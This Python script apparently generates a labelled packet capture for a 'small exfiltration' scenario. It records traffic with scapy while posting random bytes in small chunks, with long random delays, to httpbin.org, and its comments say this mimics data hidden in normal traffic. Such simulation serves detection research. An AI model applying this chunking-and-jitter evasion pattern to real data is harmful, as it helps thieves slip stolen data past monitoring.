import threading
import time
import random
import requests
import urllib3
import os
from scapy.all import sniff, wrpcap

urllib3.disable_warnings()

INTERFACE = "\\Device\\NPF_{EDF11C93-5B63-4A47-8379-16A29161FC5B}"
OUTPUT_FILE = "../2_captures/scenario4_small_exfiltration.pcap"
DURATION = 3600

def capture_traffic():
    print("Capture started...")
    packets = sniff(iface=INTERFACE, timeout=DURATION)
    wrpcap(OUTPUT_FILE, packets)
    print(f"Capture saved to {OUTPUT_FILE}")

def generate_traffic():
    print("Small exfiltration started...")
    total_sent = 0
    limit = 500 * 1024  # 500KB total
    end_time = time.time() + DURATION

    while total_sent < limit and time.time() < end_time:
        # Small random chunks blending with normal traffic
        chunk_size = random.randint(1024, 8192)
        data = os.urandom(chunk_size)
        
        try:
            requests.post(
                "https://httpbin.org/post",
                data=data,
                verify=False,
                timeout=10
            )
            total_sent += chunk_size
            print(f"Sent {total_sent/1024:.1f} KB total")
        except Exception as e:
            print(f"Failed: {e}")
        
        # Long random delay to mimic hiding in normal traffic
        time.sleep(random.uniform(30, 90))

capture_thread = threading.Thread(target=capture_traffic)
traffic_thread = threading.Thread(target=generate_traffic)

capture_thread.start()
time.sleep(2)
traffic_thread.start()

traffic_thread.join()
capture_thread.join()

print("Scenario 4 complete!")